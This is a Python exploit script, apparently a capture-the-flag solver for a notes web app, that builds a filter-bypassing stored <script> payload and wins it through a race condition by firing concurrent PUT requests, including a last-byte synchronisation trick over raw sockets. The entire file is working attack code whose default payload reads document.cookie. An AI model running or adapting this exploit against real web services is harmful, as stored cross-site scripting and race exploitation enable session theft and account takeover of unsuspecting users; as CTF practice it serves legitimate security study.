#!/usr/bin/env python3
from __future__ import annotations

import argparse
import concurrent.futures
import http.client
import random
import re
import socket
import ssl
import sys
import time
import uuid
from dataclasses import dataclass
from urllib.parse import urlencode, urlsplit

TAG_RE = re.compile(r"<(/)?\w+", re.ASCII)


def post_filter(s: str) -> str:
    return TAG_RE.sub("", s.replace("&lt;", "<").replace("&gt;", ">"))


def make_payloads(js: str) -> tuple[str, str, str]:
    long_msg = f"Xscript&gt;{js}&lt;&lt;x/script&gt;"
    short_msg = "&lt;"
    long_out = post_filter(long_msg)
    final = post_filter(short_msg) + long_out[1:]
    want = f"<script>{js}</script>"
    if final != want:
        raise SystemExit(f"payload model failed: {final!r} != {want!r}")
    if len(long_msg.encode()) > 128:
        raise SystemExit(f"long payload is {len(long_msg.encode())} bytes, max is 128")
    return long_msg, short_msg, want


@dataclass
class Resp:
    status: int
    headers: dict[str, str]
    body: bytes


def req(method: str, url: str, body: bytes | None = None, timeout: float = 8.0) -> Resp:
    u = urlsplit(url)
    conn_cls = http.client.HTTPSConnection if u.scheme == "https" else http.client.HTTPConnection
    conn = conn_cls(u.hostname, u.port, timeout=timeout)
    path = u.path or "/"
    if u.query:
        path += "?" + u.query
    headers = {"Connection": "close", "User-Agent": "codex-ltw-solve/1.0"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        conn.request(method, path, body=body, headers=headers)
        r = conn.getresponse()
        return Resp(r.status, {k.lower(): v for k, v in r.getheaders()}, r.read())
    finally:
        conn.close()


def form(message: str) -> bytes:
    return urlencode({"message": message}).encode()


def create(base: str) -> str:
    r = req("POST", base.rstrip("/") + "/create", form("init"))
    if r.status not in (302, 303, 307, 308):
        raise RuntimeError(f"create failed: HTTP {r.status}: {r.body[:120]!r}")
    note_id = r.headers.get("location", "").rstrip("/").split("/")[-1]
    uuid.UUID(note_id)
    return note_id


def put(base: str, note_id: str, msg: str) -> int:
    return req("PUT", f"{base.rstrip('/')}/notes/{note_id}", form(msg), timeout=8.0).status


def get(base: str, note_id: str) -> str:
    # Resilient: a transient 5xx / connection blip from the shared service must NOT kill the whole
    # race run. Retry a few times, then skip this round (return "") so the loop continues.
    for _ in range(6):
        try:
            r = req("GET", f"{base.rstrip('/')}/notes/{note_id}")
            if r.status == 200:
                return r.body.decode("utf-8", "replace")
        except Exception:
            pass
        time.sleep(0.5)
    return ""


def race(base: str, note_id: str, js: str, rounds: int, workers: int, pairs: int) -> str | None:
    long_msg, short_msg, want = make_payloads(js)
    print(f"note={base.rstrip('/')}/notes/{note_id}", flush=True)
    print(f"long={long_msg}", flush=True)
    print(f"short={short_msg}", flush=True)
    print(f"want={want}", flush=True)
    for i in range(1, rounds + 1):
        jobs = [long_msg, short_msg] * pairs
        random.shuffle(jobs)
        bad = 0
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
            futs = [ex.submit(put, base, note_id, msg) for msg in jobs]
            for fut in concurrent.futures.as_completed(futs):
                try:
                    if fut.result() not in (302, 303, 307, 308):
                        bad += 1
                except Exception:
                    bad += 1
        html = get(base, note_id)
        if html == want or want in html:
            print(f"hit_round={i}", flush=True)
            print(f"final_url={base.rstrip('/')}/notes/{note_id}", flush=True)
            print(f"final_body={html}", flush=True)
            return html
        if i == 1 or i % 10 == 0:
            print(f"round={i} bad={bad} body={html[:90]!r}", flush=True)
    return None


def prepare_put(base: str, note_id: str, msg: str) -> tuple[socket.socket, bytes]:
    u = urlsplit(base)
    port = u.port or (443 if u.scheme == "https" else 80)
    raw = socket.create_connection((u.hostname, port), timeout=8.0)
    raw.settimeout(8.0)
    if u.scheme == "https":
        ctx = ssl.create_default_context()
        s = ctx.wrap_socket(raw, server_hostname=u.hostname)
    else:
        s = raw
    body = form(msg)
    path = f"/notes/{note_id}"
    head = (
        f"PUT {path} HTTP/1.1\r\n"
        f"Host: {u.hostname}\r\n"
        "User-Agent: codex-ltw-prepared/1.0\r\n"
        "Connection: close\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        "\r\n"
    ).encode()
    s.sendall(head + body[:-1])
    return s, body[-1:]


def drain(sock: socket.socket) -> bool:
    try:
        while sock.recv(4096):
            pass
        return True
    except Exception:
        return False
    finally:
        try:
            sock.close()
        except Exception:
            pass


def prepared_round(base: str, note_id: str, long_msg: str, short_msg: str, pairs: int, phase: str, delay_us: int) -> int:
    items: list[tuple[str, socket.socket, bytes]] = []
    bad = 0
    jobs = [("long", long_msg), ("short", short_msg)] * pairs
    random.shuffle(jobs)
    for kind, msg in jobs:
        try:
            sock, last = prepare_put(base, note_id, msg)
            items.append((kind, sock, last))
        except Exception:
            bad += 1
    if phase in ("short-long", "long-short"):
        shorts = [x for x in items if x[0] == "short"]
        longs = [x for x in items if x[0] == "long"]
        random.shuffle(shorts)
        random.shuffle(longs)
        paired: list[tuple[str, socket.socket, bytes]] = []
        for a, b in zip(shorts, longs):
            paired.extend([a, b] if phase == "short-long" else [b, a])
        paired.extend(shorts[len(longs):])
        paired.extend(longs[len(shorts):])
        items = paired
    elif phase == "short-first":
        items.sort(key=lambda x: 0 if x[0] == "short" else 1)
    elif phase == "long-first":
        items.sort(key=lambda x: 0 if x[0] == "long" else 1)
    else:
        random.shuffle(items)

    last_kind = None
    for kind, sock, last in items:
        if last_kind is not None and kind != last_kind and delay_us > 0:
            time.sleep(delay_us / 1_000_000)
        try:
            sock.sendall(last)
        except Exception:
            bad += 1
        last_kind = kind

    with concurrent.futures.ThreadPoolExecutor(max_workers=min(128, max(1, len(items)))) as ex:
        for ok in ex.map(lambda x: drain(x[1]), items):
            if not ok:
                bad += 1
    return bad


def race_prepared(
    base: str,
    note_id: str,
    js: str,
    rounds: int,
    pairs: int,
    phase: str,
    delay_us: int,
) -> str | None:
    long_msg, short_msg, want = make_payloads(js)
    print(f"note={base.rstrip('/')}/notes/{note_id}", flush=True)
    print(f"long={long_msg}", flush=True)
    print(f"short={short_msg}", flush=True)
    print(f"want={want}", flush=True)
    print(f"strategy=prepared phase={phase} delay_us={delay_us}", flush=True)
    for i in range(1, rounds + 1):
        bad = prepared_round(base, note_id, long_msg, short_msg, pairs, phase, delay_us)
        html = get(base, note_id)
        if html == want or want in html:
            print(f"hit_round={i}", flush=True)
            print(f"final_url={base.rstrip('/')}/notes/{note_id}", flush=True)
            print(f"final_body={html}", flush=True)
            return html
        if i == 1 or i % 5 == 0:
            print(f"round={i} bad={bad} body={html[:90]!r}", flush=True)
    return None


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="https://ltw.chals.sekai.team")
    ap.add_argument("--note-id")
    ap.add_argument("--js", default="console.log(document.cookie)")
    ap.add_argument("--rounds", type=int, default=120)
    ap.add_argument("--workers", type=int, default=48)
    ap.add_argument("--pairs", type=int, default=48)
    ap.add_argument("--strategy", choices=("threaded", "prepared"), default="threaded")
    ap.add_argument("--phase", choices=("random", "short-first", "long-first", "short-long", "long-short"), default="random")
    ap.add_argument("--delay-us", type=int, default=0)
    args = ap.parse_args()

    make_payloads(args.js)
    note_id = args.note_id or create(args.base_url)
    if args.strategy == "prepared":
        html = race_prepared(args.base_url, note_id, args.js, args.rounds, args.pairs, args.phase, args.delay_us)
    else:
        html = race(args.base_url, note_id, args.js, args.rounds, args.workers, args.pairs)
    return 0 if html is not None else 1


if __name__ == "__main__":
    sys.exit(main())
